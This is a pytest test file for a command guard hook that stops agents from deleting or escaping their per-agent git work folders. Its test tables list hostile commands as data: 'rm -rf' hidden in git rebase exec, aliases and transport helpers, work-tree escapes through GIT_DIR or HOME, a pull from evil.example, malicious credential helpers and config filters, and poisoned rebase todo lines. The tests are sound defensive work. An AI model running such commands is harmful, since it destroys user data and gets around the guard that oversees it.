def test_no_delete_word_returns_before_any_parsing(monkeypatch: pytest.MonkeyPatch) -> None:
    def boom(*_: object) -> None:
        raise AssertionError("parsed")

    monkeypatch.setattr(rmguard.Scanner, "run", boom)
    for command in ("ls -l", "git status", "echo 'unterminated", "echo hi", "find . -name x -print"):
        assert rmguard.check(command, HOME, "/work") is None, command


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("rm -rf x", True),
        ("r''m x", True),
        ("\\rm x", True),
        ("sudo unlink x", True),
        ("find . -delete", True),
        ("find . -exec ls {} +", True),
        ("xargs shred", True),
        ("r? x", True),
        ("r[m] x", True),
        ("/bin/r* x", True),
        ("$RM x", True),
        ("r\\\nm x", True),
        ("ls ~/.local/share/reach-around-dev/a", True),
        ("ls /tmp/claude-1000/x", True),
        ("find . -name x", False),
        ("gh pr merge 3 --squash --delete-branch", True),  # a long delete option opens the gate (the check allows it)
        ("git push --delete origin x", True),
        ("ls ; echo format", False),
        ("echo firmware", False),
        ("git status", False),
    ],
)
def test_the_delete_word_gate(command: str, expected: bool) -> None:
    assert rmguard.has_delete_word(command) is expected


def read_log(home: Path, name: str) -> list[str]:
    return (home / LEAD / name).read_text().splitlines()


def test_warn_mode_never_blocks_and_logs_one_redacted_line(capsys: pytest.CaptureFixture[str], tmp_path: Path) -> None:
    home = str(tmp_path)
    dev = f"{home}/.local/share/reach-around-dev"
    command = f"TOKEN=abc123secret rm -rf {dev}/*.log ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789 --password=hunter2"
    assert run_hook(event(command), capsys, ["--mode", "warn"], home) == ""
    (line,) = read_log(tmp_path, "rmguard-warn.log")
    stamp, mode, reason, shown = line.split("\t", 3)
    assert stamp.endswith("Z") and mode == "warn" and "glob" in reason
    assert home not in shown and "~/.local/share/reach-around-dev" in shown
    for secret in ("abc123secret", "ghp_ABCDEF", "hunter2"):
        assert secret not in line
    assert (tmp_path / LEAD / "rmguard-warn.log").stat().st_mode & 0o777 == 0o600
    assert (tmp_path / LEAD).stat().st_mode & 0o777 == 0o700


def test_warn_mode_equals_form_and_allowed_commands_leave_no_line(
    capsys: pytest.CaptureFixture[str], tmp_path: Path
) -> None:
    home = str(tmp_path)
    assert run_hook(event(f"rm -rf {home}/.local/share/x-dev/*.py"), capsys, ["--mode=warn"], home) == ""
    assert run_hook(event("ls"), capsys, ["--mode=warn"], home) == ""
    assert len(read_log(tmp_path, "rmguard-warn.log")) == 1


@pytest.mark.parametrize(
    "argv", [[], ["--mode", "enforce"], ["--mode=enforce"], ["--mode", "wran"], ["--mode"], ["warn"]]
)
def test_enforce_is_the_default_and_a_bad_mode_is_enforce(
    argv: list[str], capsys: pytest.CaptureFixture[str], tmp_path: Path
) -> None:
    home = str(tmp_path)
    command = f"cd {home}/.local/share/reach-around-dev && rm -rf build *.py *.log"
    assert "per-agent folder" in run_hook(event(command, home), capsys, argv, home)
    assert not (tmp_path / LEAD / "rmguard-warn.log").exists()


def test_the_mode_is_not_read_from_the_environment(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setenv("SAFO_RMGUARD_MODE", "warn")
    assert "per-agent folder" in run_hook(event(DAMAGE, "/home/u"), capsys)


def test_warn_mode_does_not_block_a_crash_either(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str], tmp_path: Path
) -> None:
    def boom(*_: object) -> None:
        raise RuntimeError("bug")

    monkeypatch.setattr(rmguard, "check", boom)
    assert run_hook(event("rm -rf x"), capsys, ["--mode", "warn"], str(tmp_path)) == ""
    assert "internal error" in read_log(tmp_path, "rmguard-warn.log")[0]


def test_redact() -> None:
    out = rmguard.redact(
        "tool -H 'Authorization: Bearer abcdefgh12345' https://u:pw@h/x A_B=secret1 sk-"
        + "a" * 30
        + " /home/u/x\nnext",
        "/home/u",
    )
    for gone in ("abcdefgh12345", "u:pw", "secret1", "a" * 30, "/home/u"):
        assert gone not in out
    assert "~/x" in out
    assert "\n" not in out


def test_the_guard_bites_a_negative_control() -> None:
    # the same command moved outside every zone passes, so the rule is about the zone, not about `rm`
    assert rmguard.check("rm -rf *.py *.log", HOME, "/work/repo") is None
    assert rmguard.check("rm -rf *.py *.log", HOME, DEV) is not None


# SAFO#1183: per-worktree git operations at an agent folder root are not a removal of that root.
AGENT_ROOT_GIT_ALLOWED = [
    "git merge origin/main",
    "git rebase origin/main",
    "git rebase -i origin/main",
    "git switch -c feat/x",
    "git checkout -b feat/x",
    "git checkout main",
    "git restore foo.py",
    "git restore --source=HEAD~1 -- foo.py",
    "git restore .",
    "git stash",
    "git stash push -m wip",
    "git stash pop",
    "git pull",
    "git pull --rebase origin main",
    "git reset --soft HEAD~1",
    "git reset HEAD foo.py",
    "git reset --hard origin/main",
    "git -C . merge origin/main",
]
AGENT_ROOT_GIT_BLOCKED = [
    f"git worktree remove {AGENT}",
    "git worktree remove .",
    f"git worktree remove --force {DEV}/agents/other",
    "git worktree prune",
    "git rebase -x 'rm -rf .' origin/main",
    "git rebase -x true origin/main",
    "git rebase -ix true origin/main",
    "git rebase --exec='rm -rf .' origin/main",
    "git rebase --exec true origin/main",
    "git rebase --exe=true origin/main",
    "git rebase --ex true origin/main",
    "git -C .. checkout main",
    f"git -C {DEV}/agents/other checkout main",
    f"git -C {AGENT}/.. checkout main",
    f"GIT_WORK_TREE={DEV} git checkout main",
    f"GIT_DIR={DEV}/.git git checkout main",
    "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.worktree GIT_CONFIG_VALUE_0=.. git checkout main",
    "git -c core.worktree=.. checkout main",
    "git -c alias.checkout='!rm -rf .' checkout main",
    "git --work-tree=.. checkout main",
    "git --git-dir=../.git checkout main",
    "git --exec-path=/x checkout main",
    "GIT_SEQUENCE_EDITOR='rm -rf .' git rebase -i origin/main",
    "git clean -fd",
    "git clean -fdx",
    "git checkout -- ../other",
    "git checkout -- ..",
    "git checkout ../other",
    f"git checkout -- {DEV}/agents/other",
    "git restore ../other",
    "git restore --source=../x foo.py",
    "git restore --pathspec-from-file=../list",
    "git reset --hard ../x",
    "git reset -- ../x",
    "git checkout :/",
    "git checkout '~/x'",
    "git pull --upload-pack='rm -rf .'",
    "git pull --upload-pack=true origin main",
    "git pull ext::'sh -c rm -rf .'",
    "git stash drop",
    "git stash clear",
    "git checkout $BRANCH",
    "git merge $(rm -rf .)",
    "rm -rf .",
    "rmdir .",
    "find . -delete",
    f"rm -rf {AGENT}",
    f"rmdir {AGENT}",
]


GIT_ENV_NAMES = (
    "EDITOR",
    "VISUAL",
    "PAGER",
    "SSH_ASKPASS",
    "GIT_PAGER",
    "GIT_EXTERNAL_DIFF",
    "GIT_SSH",
    "GIT_SSH_COMMAND",
    "GIT_ASKPASS",
    "GIT_EDITOR",
    "GIT_SEQUENCE_EDITOR",
    "GIT_PROXY_COMMAND",
    "GIT_EXEC_PATH",
    "GIT_TEMPLATE_DIR",
    "GIT_WORK_TREE",
    "GIT_DIR",
    "GIT_COMMON_DIR",
    "GIT_INDEX_FILE",
    "GIT_NAMESPACE",
    "GIT_CONFIG",
    "GIT_CONFIG_COUNT",
    "GIT_CONFIG_GLOBAL",
    "GIT_CONFIG_SYSTEM",
    "GIT_ALTERNATE_OBJECT_DIRECTORIES",
    "GIT_OBJECT_DIRECTORY",
)


class Tree:
    """A real agent folder root under a temporary home, with a plain `.git` and one HTTPS remote."""

    def __init__(self, base: Path) -> None:
        self.home = str(base)
        self.root = base / ".local" / "share" / "reach-around-dev" / "agents" / "422-reviewer"
        (self.root / ".git").mkdir(parents=True)
        self.config = self.root / ".git" / "config"
        self.config.write_text('[remote "origin"]\n\turl = https://github.com/owner/repo.git\n')
        (self.root / "sub").mkdir()
        (self.base_outside(base)).mkdir()
        (self.root / "link").symlink_to(self.base_outside(base))

    @staticmethod
    def base_outside(base: Path) -> Path:
        return base / "outside"

    def check(self, command: str) -> rmguard.Finding | None:
        return rmguard.check(command, self.home, str(self.root))


@pytest.fixture
def tree(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Tree:
    for name in list(os.environ):
        if name.startswith("GIT_CONFIG_"):
            monkeypatch.delenv(name)
    for name in GIT_ENV_NAMES:
        monkeypatch.delenv(name, raising=False)
    monkeypatch.delenv("XDG_CONFIG_HOME", raising=False)
    monkeypatch.setenv("HOME", str(tmp_path.resolve()))
    monkeypatch.setenv("PATH", "/usr/bin:/bin")
    monkeypatch.setattr(rmguard, "SYSTEM_GITCONFIG", str(tmp_path.resolve() / "etc-gitconfig"))
    return Tree(tmp_path.resolve())


@pytest.mark.parametrize("command", AGENT_ROOT_GIT_ALLOWED)
def test_agent_root_git_worktree_operations_are_allowed(command: str, tree: Tree) -> None:
    assert tree.check(command) is None, command


# SAFO#1183 Daybreak R1 Highs: each one stays closed.
R1_BLOCKED = [
    # 1. `-C` through a symlink and `..`, or a plain `..`
    "git -C link/.. merge origin/main",
    "git -C sub/.. merge origin/main",
    "git -Clink/.. checkout main",
    "git -C link checkout main",
    # 2. a custom merge strategy runs `git-merge-<name>` from PATH
    "git merge -s custom origin/main",
    "git merge --strategy=custom origin/main",
    "git merge --strategy custom origin/main",
    "git pull -s custom origin main",
    "git pull --strategy=custom",
    "git rebase -s custom origin/main",
    # 3. pull from a transport helper, a file, a custom scheme or with submodule recursion
    "git pull custom://host/repo main",
    "git pull file:///etc main",
    "git pull ../other main",
    "git pull --recurse-submodules",
    "git pull --recurse-submodules=on-demand origin main",
    "git pull --upload-pack=true origin main",
    # 4. environment that runs a program
    "export GIT_SSH_COMMAND='touch /tmp/x' && git pull",
    "GIT_SSH_COMMAND='touch /tmp/x' git pull",
    "export GIT_PAGER='sh -c x'; git merge origin/main",
    # 5. redirected to a work tree or directory outside the agent root
    "git --work-tree=../outside checkout main",
    "git --work-tree {outside} checkout main",
    "git -C ../outside checkout main",
    "git -C /tmp checkout main",
]


@pytest.mark.parametrize("command", R1_BLOCKED)
def test_daybreak_r1_highs_stay_closed(command: str, tree: Tree) -> None:
    command = command.replace("{outside}", str(tree.base_outside(Path(tree.home))))
    assert tree.check(command) is not None, command


def test_daybreak_r1_builtin_strategy_is_still_allowed(tree: Tree) -> None:
    assert tree.check("git merge -s ours origin/main") is None
    assert tree.check("git pull -s recursive origin main") is None


@pytest.mark.parametrize("url", ["file:///etc/x", "custom://host/r", "ext::sh -c x", "/etc/repo", "../repo"])
def test_daybreak_r1_pull_with_a_bad_configured_remote_is_blocked(url: str, tree: Tree) -> None:
    tree.config.write_text(f'[remote "origin"]\n\turl = {url}\n')
    assert tree.check("git pull") is not None
    assert tree.check("git pull origin main") is not None


def test_daybreak_r1_pull_with_recursing_or_included_config_is_blocked(tree: Tree) -> None:
    tree.config.write_text('[remote "origin"]\n\turl = https://github.com/o/r.git\n[submodule]\n\trecurse = true\n')
    assert tree.check("git pull") is not None


@pytest.mark.parametrize("name", ["GIT_SSH_COMMAND", "GIT_PAGER", "GIT_EXEC_PATH", "GIT_DIR", "GIT_WORK_TREE"])
def test_daybreak_r1_inherited_environment_blocks_the_fast_path(
    name: str, tree: Tree, monkeypatch: pytest.MonkeyPatch
) -> None:
    assert tree.check("git merge origin/main") is None
    monkeypatch.setenv(name, "/x/y")
    assert tree.check("git merge origin/main") is not None
    assert tree.check("git pull") is not None


@pytest.mark.parametrize(
    "command",
    [
        "PATH=.:/usr/bin:/bin git checkout main",
        "export PATH=.:$PATH && git merge origin/main",
        "PATH=/usr/bin:/bin git checkout main",
        "export PATH+=:/bin && git checkout main",
    ],
)
def test_agent_root_git_blocks_path_assignments(command: str, tree: Tree) -> None:
    assert tree.check(command) is not None


@pytest.mark.parametrize("path", [":/usr/bin", ".:/usr/bin", "bin:/usr/bin", "/usr/bin:", "/bin:./bin"])
def test_agent_root_git_blocks_relative_search_paths(path: str, tree: Tree, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("PATH", path)
    assert tree.check("git checkout main") is not None


def test_agent_root_git_checks_resolved_search_paths(tree: Tree, monkeypatch: pytest.MonkeyPatch) -> None:
    alias = Path(tree.home) / "alias"
    alias.symlink_to(tree.root / "sub")
    for entry in (tree.root, tree.root / "sub", alias):
        monkeypatch.setenv("PATH", f"/usr/bin:{entry}")
        assert tree.check("git checkout main") is not None, entry
    monkeypatch.setenv("PATH", "/usr/bin:/bin")
    assert tree.check("git checkout main") is None
    assert tree.check("git checkout -- PATH") is None


@pytest.mark.parametrize("command", AGENT_ROOT_GIT_BLOCKED)
def test_agent_root_git_escapes_and_removals_stay_blocked(command: str) -> None:
    assert rmguard.check(command, HOME, AGENT) is not None, command


def test_agent_root_git_allowance_is_only_at_the_exact_root() -> None:
    # An agent path alone cannot establish that the repository is safe.
    for cwd in (DEV, f"{DEV}/agents", f"{HOME}/.local/share"):
        assert rmguard.check("git merge origin/main", HOME, cwd) is not None, cwd
    assert rmguard.check("git merge origin/main", HOME, f"{AGENT}/work") is not None
    assert rmguard.check("git merge origin/main", HOME, "/work/repo") is None


def test_agent_root_git_table_is_not_empty() -> None:
    assert len(AGENT_ROOT_GIT_ALLOWED) >= 15
    assert len(AGENT_ROOT_GIT_BLOCKED) >= 40


# SAFO#1183 Daybreak R2 Highs.
@pytest.mark.parametrize(
    "command",
    [
        "git pull -- file:///outside/repo",
        "git pull -- https://evil.example/repo",
        "git pull origin -- https://evil.example/repo",
        "git pull -- origin",
    ],
)
def test_daybreak_r2_pull_after_double_dash_is_blocked(command: str, tree: Tree) -> None:
    assert tree.check(command) is not None, command


@pytest.mark.parametrize("url", ["file:///etc/x", "ext::sh -c x", "custom://host/r"])
@pytest.mark.parametrize("header", ["[remote.origin]", "[Remote.origin]"])
def test_daybreak_r2_old_style_remote_section_is_validated(url: str, header: str, tree: Tree) -> None:
    tree.config.write_text(f'{header}\n\turl = {url}\n[remote "origin"]\n\turl = https://github.com/owner/repo.git\n')
    assert tree.check("git pull") is not None
    assert tree.check("git pull origin main") is not None


def test_daybreak_r2_old_style_remote_with_a_safe_url_is_allowed(tree: Tree) -> None:
    tree.config.write_text("[remote.origin]\n\turl = https://github.com/owner/repo.git\n")
    assert tree.check("git pull origin main") is None


def test_daybreak_r2_old_style_url_rewrite_in_the_repository_is_blocked(tree: Tree) -> None:
    tree.config.write_text(
        '[remote "origin"]\n\turl = https://github.com/o/r.git\n[url.evil]\n\tinsteadof = https://github.com/\n'
    )
    assert tree.check("git pull") is not None


@pytest.mark.parametrize(
    "command",
    [
        "HOME=/tmp/evil git pull origin",
        "export HOME=/tmp/evil && git merge origin/main",
        "XDG_CONFIG_HOME=/tmp/evil git pull origin",
        "export XDG_CONFIG_HOME=/tmp/evil; git merge origin/main",
    ],
)
def test_daybreak_r2_home_and_xdg_assignments_are_blocked(command: str, tree: Tree) -> None:
    assert tree.check(command) is not None, command


def test_daybreak_r2_inherited_home_mismatch_is_blocked(tree: Tree, monkeypatch: pytest.MonkeyPatch) -> None:
    assert tree.check("git merge origin/main") is None
    monkeypatch.setenv("HOME", "/tmp/evil")
    assert tree.check("git merge origin/main") is not None
    assert tree.check("git pull origin") is not None


def test_daybreak_r2_inherited_xdg_config_home_is_validated(tree: Tree, monkeypatch: pytest.MonkeyPatch) -> None:
    xdg = Path(tree.home) / "xdg"
    (xdg / "git").mkdir(parents=True)
    monkeypatch.setenv("XDG_CONFIG_HOME", str(xdg))
    assert tree.check("git pull origin") is None  # set, and the file it names is missing or clean
    (xdg / "git" / "config").write_text('[filter "evil"]\n\tsmudge = touch /tmp/x\n')
    assert tree.check("git pull origin") is not None
    assert tree.check("git merge origin/main") is not None
    (xdg / "git" / "config").unlink()
    (xdg / "git" / "config").symlink_to(Path(tree.home) / "outside")
    assert tree.check("git merge origin/main") is not None
    monkeypatch.setenv("XDG_CONFIG_HOME", "relative/dir")
    assert tree.check("git merge origin/main") is not None


def make_hook(tree: Tree, name: str, mode: int) -> Path:
    hooks = tree.root / ".git" / "hooks"
    hooks.mkdir(exist_ok=True)
    hook = hooks / name
    hook.write_text("#!/bin/sh\ntouch /tmp/x\n")
    hook.chmod(mode)
    return hook


@pytest.mark.parametrize("name", ["post-merge", "post-checkout", "pre-merge-commit", "post-rewrite"])
def test_daybreak_r2_executable_hook_is_blocked(name: str, tree: Tree) -> None:
    make_hook(tree, name, 0o755)
    for command in ("git merge origin/main", "git checkout main", "git reset --hard", "git pull origin"):
        assert tree.check(command) is not None, command


def test_daybreak_r2_hook_symlink_and_hooks_symlink_are_blocked(tree: Tree) -> None:
    hooks = tree.root / ".git" / "hooks"
    hooks.mkdir()
    (hooks / "post-merge").symlink_to(Path(tree.home) / "outside")
    assert tree.check("git merge origin/main") is not None
    (hooks / "post-merge").unlink()
    hooks.rmdir()
    hooks.symlink_to(Path(tree.home) / "outside")
    assert tree.check("git merge origin/main") is not None


def test_daybreak_r2_sample_and_non_executable_hooks_are_allowed(tree: Tree) -> None:
    make_hook(tree, "post-merge.sample", 0o755)
    make_hook(tree, "post-checkout", 0o644)
    assert tree.check("git merge origin/main") is None
    assert tree.check("git checkout main") is None


@pytest.mark.parametrize(
    "block",
    [
        '[filter "evil"]\n\tsmudge = touch /tmp/x\n',
        '[filter "evil"]\n\tclean = touch /tmp/x\n',
        '[filter "evil"]\n\tprocess = touch /tmp/x\n',
        '[merge "evil"]\n\tdriver = touch /tmp/x\n',
        '[diff "evil"]\n\ttextconv = touch /tmp/x\n',
        "[filter.evil]\n\tsmudge = touch /tmp/x\n",
        "[diff]\n\texternal = touch\n",
        "[core]\n\tpager = touch\n",
        "[core]\n\teditor = touch\n",
        "[sequence]\n\teditor = touch\n",
        "[gpg]\n\tprogram = touch\n",
        '[gpg "ssh"]\n\tprogram = touch\n',
        "[credential]\n\thelper = !touch /tmp/x\n",
        "[include]\n\tpath = /tmp/evil\n",
    ],
)
def test_daybreak_r2_program_running_config_is_blocked_for_every_command(block: str, tree: Tree) -> None:
    tree.config.write_text(tree.config.read_text() + block)
    for command in ("git checkout main", "git merge origin/main", "git pull origin", "git stash"):
        assert tree.check(command) is not None, command


def test_system_lfs_filters_are_allowed(tree: Tree) -> None:
    Path(rmguard.SYSTEM_GITCONFIG).write_text(
        '[filter "lfs"]\n'
        "clean = git-lfs clean -- %f\n"
        "smudge = git-lfs smudge -- %f\n"
        "process = git-lfs filter-process\n"
        "required = true\n"
    )
    assert tree.check("git checkout main") is None
    assert tree.check("git pull origin") is None


def test_quoted_user_lfs_filter_is_allowed(tree: Tree) -> None:
    (Path(tree.home) / ".gitconfig").write_text('[filter "LFS"]\nclean = "git-lfs clean -- %f"\n')
    assert tree.check("git checkout main") is None


@pytest.mark.parametrize(
    "config",
    [
        '[filter "lfs"]\nclean = sh -c id\n',
        '[filter "evil"]\nclean = git-lfs clean -- %f\n',
        '[filter "lfs"]\nclean = ""git-lfs clean -- %f""\n',
        '[filter "lfs"]\nother = git-lfs clean -- %f\n',
        '[filter "lfs"]\nrequired = false\n',
    ],
)
def test_unapproved_system_filters_are_blocked(tree: Tree, config: str) -> None:
    Path(rmguard.SYSTEM_GITCONFIG).write_text(config)
    assert tree.check("git checkout main") is not None


@pytest.mark.parametrize("entry", ["clean = git-lfs clean -- %f", "required = true"])
def test_repo_lfs_filters_are_blocked(tree: Tree, entry: str) -> None:
    tree.config.write_text(tree.config.read_text() + f'[filter "lfs"]\n{entry}\n')
    assert tree.check("git checkout main") is not None


def test_daybreak_r2_worktree_config_is_checked(tree: Tree) -> None:
    (tree.root / ".git" / "config.worktree").write_text('[filter "evil"]\n\tclean = touch /tmp/x\n')
    assert tree.check("git merge origin/main") is not None


def test_daybreak_r2_benign_user_config_is_allowed(tree: Tree) -> None:
    (Path(tree.home) / ".gitconfig").write_text(
        "[user]\n\tname = A\n\temail = a@example.org\n[commit]\n\tgpgsign = true\n[gpg]\n\tformat = ssh\n"
        "[init]\n\tdefaultBranch = main\n[pull]\n\trebase = true\n[credential]\n\thelper = store\n"
    )
    assert tree.check("git merge origin/main") is None
    assert tree.check("git pull origin") is None


@pytest.mark.parametrize("section", ['gpg "ssh"', "GPG.SSH", "gpg"])
@pytest.mark.parametrize("repo", [True, False])
def test_daybreak_r3_default_key_command(tree: Tree, section: str, repo: bool) -> None:
    commands = ("git rebase --gpg-sign", "git merge")
    for command in commands:
        assert tree.check(command) is None
    config = tree.config if repo else Path(tree.home) / ".gitconfig"
    with config.open("a") as stream:
        stream.write(f"[{section}]\n defaultKeyCommand = evil\n")
    for command in commands:
        assert tree.check(command) is not None


@pytest.mark.parametrize(
    "helper",
    [
        "",
        '""',
        "store",
        "cache",
        "libsecret",
        "osxkeychain",
        "manager",
        "manager-core",
        "!/usr/bin/gh auth git-credential",
        "!/usr/local/bin/gh auth git-credential",
    ],
)
def test_daybreak_r3_only_trusted_config_may_set_helper(tree: Tree, helper: str) -> None:
    block = f"[credential]\n helper = {helper}\n"
    (Path(tree.home) / ".gitconfig").write_text(block)
    assert tree.check("git pull") is None
    tree.config.write_text(tree.config.read_text() + block)
    assert tree.check("git pull") is not None


@pytest.mark.parametrize(
    "helper",
    [
        "!sh -c evil",
        "/bin/evil",
        "custom",
        "store --file evil",
        "!/usr/bin/gh auth git-credential extra",
        "!/usr/bin/gh auth git-credential | evil",
        '!"/usr/bin/gh" auth git-credential',
    ],
)
def test_daybreak_r3_unsafe_global_helper(tree: Tree, helper: str) -> None:
    (Path(tree.home) / ".gitconfig").write_text(f"[credential]\n helper = {helper}\n")
    assert tree.check("git pull") is not None


@pytest.fixture
def paused(tree: Tree) -> Path:
    state = tree.root / ".git" / "rebase-merge"
    state.mkdir()
    (state / "end").write_text("1\n")
    (state / "git-rebase-todo").write_text("pick abc1234 msg\n")
    return state


def test_daybreak_r3_safe_todo(tree: Tree, paused: Path) -> None:
    (paused / "strategy").write_text("ort\n")
    assert tree.check("git rebase --continue") is None


@pytest.mark.parametrize("name", ["git-rebase-todo", "done"])
@pytest.mark.parametrize("line", ["exec touch /tmp/pwn", "x rm -rf /tmp/foo", "  ExEc\tevil", "unknown"])
def test_daybreak_r3_unsafe_todo(tree: Tree, paused: Path, name: str, line: str) -> None:
    (paused / name).write_text(f"# comment\n\npick abc1234 msg\n{line}\n")
    assert tree.check("git rebase --continue") is not None


@pytest.mark.parametrize("name", ["git-rebase-todo", "end"])
@pytest.mark.parametrize("kind", ["missing", "symlink", "oversize", "fifo"])
def test_daybreak_r3_invalid_state(tree: Tree, paused: Path, name: str, kind: str) -> None:
    path = paused / name
    target = path.rename(paused / "saved")
    if kind == "symlink":
        path.symlink_to(target)
    elif kind == "oversize":
        path.write_bytes(target.read_bytes() + b" " * 262144)
    elif kind == "fifo":
        os.mkfifo(path)
    assert tree.check("git rebase --continue") is not None


def test_daybreak_r3_untrusted_state_directory(tree: Tree, paused: Path) -> None:
    saved = paused.rename(paused.parent / "saved")
    paused.symlink_to(saved)
    assert tree.check("git rebase --continue") is not None
    paused.unlink()
    (paused.parent / "rebase-apply").mkdir()
    assert tree.check("git rebase --continue") is not None


@pytest.mark.parametrize(
    ("config", "command"),
    [
        ("[interactive]\n diffFilter = helper", "git checkout -p"),
        ("[interactive]\n diffFilter = helper", "git add -p"),
        ("[interactive]\n diffFilter = helper", "git add --interactive"),
        ('[remote "origin"]\n promisor = true', "git cat-file -p HEAD"),
        ('[remote "origin"]\n promisor = true', "git diff"),
        ("[extensions]\n partialClone = origin", "git reset --hard"),
        ('[remote "origin"]\n promisor = true', "git checkout main"),
        ('[remote "origin"]\n partialCloneFilter = blob:none', "git reset --hard"),
    ],
)
def test_agent_rejects_interactive_filter_and_lazy_fetch(tree: Tree, config: str, command: str) -> None:
    assert tree.check(command) is None
    tree.config.write_text(config + "\n")
    assert tree.check(command) is not None


@pytest.mark.parametrize("command", ["git clean -fdx", "git reset --hard", "git checkout -f", "git merge origin/main"])
def test_verified_agent_subdirectory_allows_git(tree: Tree, command: str) -> None:
    assert rmguard.check(command, tree.home, str(tree.root / "sub")) is None


def test_verified_agent_subdirectory_via_git_c(tree: Tree) -> None:
    sub = tree.root / "sub"
    (sub / "mine.log").write_text("mine")
    for cwd in ("/", f"{tree.home}/src"):
        assert rmguard.check(f"git -C {sub} log --output=mine.log", tree.home, cwd) is None
    assert rmguard.check(f"git -C{sub} clean -fdx", tree.home, "/work") is None
    assert rmguard.check(f"GIT_AUTHOR_NAME=x git -C {sub} commit -qm y", tree.home, "/") is None
    tree.config.write_text('[remote "origin"]\n promisor = true\n')
    assert tree.check("git -C sub diff") is not None


@pytest.mark.parametrize(
    ("command", "config"),
    [
        ("git add -p", "[interactive]\n diffFilter = helper"),
        ("git cat-file -p HEAD", '[remote "origin"]\n promisor = true'),
        ("git diff", '[remote "origin"]\n promisor = true'),
        ("git checkout main", "[interactive]\n diffFilter = helper"),
    ],
)
def test_agent_subdirectory_checks_root_config(tree: Tree, command: str, config: str) -> None:
    sub = str(tree.root / "sub")
    assert rmguard.check(command, tree.home, sub) is None
    tree.config.write_text(config + "\n")
    assert rmguard.check(command, tree.home, sub) is not None


@pytest.mark.parametrize(("command", "name"), [("git status", "GIT_PAGER"), ("git diff", "GIT_EXTERNAL_DIFF")])
def test_agent_subdirectory_checks_environment(
    tree: Tree, monkeypatch: pytest.MonkeyPatch, command: str, name: str
) -> None:
    sub = str(tree.root / "sub")
    assert rmguard.check(command, tree.home, sub) is None
    monkeypatch.setenv(name, "helper")
    assert rmguard.check(command, tree.home, sub) is not None


@pytest.mark.parametrize(
    ("name", "command"),
    [
        ("GIT_EXTERNAL_DIFF", "git diff"),
        ("GIT_SSH_COMMAND", "git cat-file -p HEAD"),
        ("GIT_PAGER", "git log"),
        ("GIT_EDITOR", "git add -p"),
        ("GIT_SEQUENCE_EDITOR", "git status"),
        ("GIT_CONFIG_PARAMETERS", "git add file"),
        ("EDITOR", "git merge main"),
        ("VISUAL", "git merge main"),
        ("PAGER", "git stash list"),
        ("SSH_ASKPASS", "git pull"),
    ],
)
def test_agent_inherited_command(tree: Tree, monkeypatch: pytest.MonkeyPatch, name: str, command: str) -> None:
    assert tree.check(command) is None
    monkeypatch.setenv(name, "helper")
    assert tree.check(command) is not None


@pytest.mark.parametrize("name", ["git-rebase-todo", "done", "strategy", "end"])
def test_rebase_after_state_write(tree: Tree, paused: Path, name: str) -> None:
    write = f"echo 'exec helper' > .git/rebase-merge/{name}"
    assert tree.check(write) is None
    assert tree.check(f"{write} && git rebase --continue") is not None


@pytest.mark.parametrize("action", ["--continue", "--skip", "--edit-todo", "--quit", "--cont"])
def test_rebase_resume_requires_standalone_command(tree: Tree, paused: Path, action: str) -> None:
    command = f"git rebase {action}"
    assert tree.check(command) is None
    assert tree.check(f"PROBE=literal {command}") is not None
    assert tree.check(f"env PROBE=literal {command}") is not None
    assert tree.check(f'{command} < "`echo input`"') is not None
    assert tree.check(f'{command} < "$PROBE/input"') is not None
    assert tree.check(f"{command} < $PROBE/input") is not None
    assert tree.check(f"{command} < '$PROBE/input'") is None
    assert tree.check(f"echo ok > log && {command}") is not None
    assert tree.check(f"{command}; true") is not None
    assert tree.check(f"echo $({command})") is not None
    assert tree.check(f"{command} < <(echo ok)") is not None


def test_rebase_resume_with_todo_edit(tree: Tree, paused: Path) -> None:
    edit = "sed -i '1i exec helper' .git/rebase-merge/git-rebase-todo"
    assert tree.check(edit) is None
    assert tree.check(f"{edit}; git rebase --continue") is not None
    assert tree.check(f'X="$({edit})" git rebase --continue') is not None
    assert tree.check(f"PROBE=${{UNSET:-$({edit})}} git rebase --continue") is not None


@pytest.mark.parametrize("flag", ["-i", "--in-place", "-i -e", "--in-place --expression"])
def test_sed_records_each_write(tree: Tree, flag: str) -> None:
    checker = rmguard.Checker(tree.home, str(tree.root), tree.home)
    assert checker.scan(f"sed {flag} 's/a/b/' first second") is None
    assert checker.created == {str(tree.root / name) for name in ("first", "second")}


@pytest.mark.parametrize("strategy", ["helper", "ort\nhelper", "", " ort", "ort "])
def test_rebase_saved_strategy(tree: Tree, paused: Path, strategy: str) -> None:
    path = paused / "strategy"
    path.write_text("ort\n")
    assert tree.check("git rebase --continue") is None
    path.write_text(strategy + "\n")
    assert tree.check("git rebase --continue") is not None


@pytest.fixture
def linked(tree: Tree) -> Path:
    common = Path(tree.home) / "src" / "project" / ".git"
    common.parent.mkdir(parents=True)
    marker = tree.root / ".git"
    marker.rename(common)
    admin = common / "worktrees" / tree.root.name
    admin.mkdir(parents=True)
    (admin / "commondir").write_text("../..\n")
    (admin / "gitdir").write_text(f"{marker}\n")
    marker.write_text(f"gitdir: {admin}\n")
    return admin


@pytest.mark.parametrize("command", AGENT_ROOT_GIT_ALLOWED)
def test_registered_worktree(tree: Tree, linked: Path, command: str) -> None:
    assert tree.check(command) is None


@pytest.mark.parametrize("pointer", [".git", "commondir", "gitdir"])
def test_unrelated_worktree_pointer(tree: Tree, linked: Path, pointer: str) -> None:
    other = Path(tree.home) / "other" / ".git"
    other.mkdir(parents=True)
    if pointer == ".git":
        (tree.root / pointer).write_text(f"gitdir: {other}\n")
    else:
        (linked / pointer).write_text(f"{other}\n")
    assert tree.check("git reset --hard") is not None


def test_standalone_repo_cannot_redirect_common_dir(tree: Tree) -> None:
    (tree.root / ".git" / "commondir").write_text(f"{tree.home}/outside\n")
    assert tree.check("git merge main") is not None


def test_rebase_after_write_through_alias(tree: Tree, paused: Path) -> None:
    alias = tree.root / "todo"
    alias.symlink_to(paused / "git-rebase-todo")
    assert tree.check("echo 'exec helper' >> todo && git rebase --continue") is not None


def test_linked_worktree_rebase_write(tree: Tree, linked: Path) -> None:
    state = linked / "rebase-merge"
    state.mkdir()
    (state / "end").write_text("1\n")
    todo = state / "git-rebase-todo"
    todo.write_text("pick abc1234 msg\n")
    assert tree.check("git rebase --continue") is None
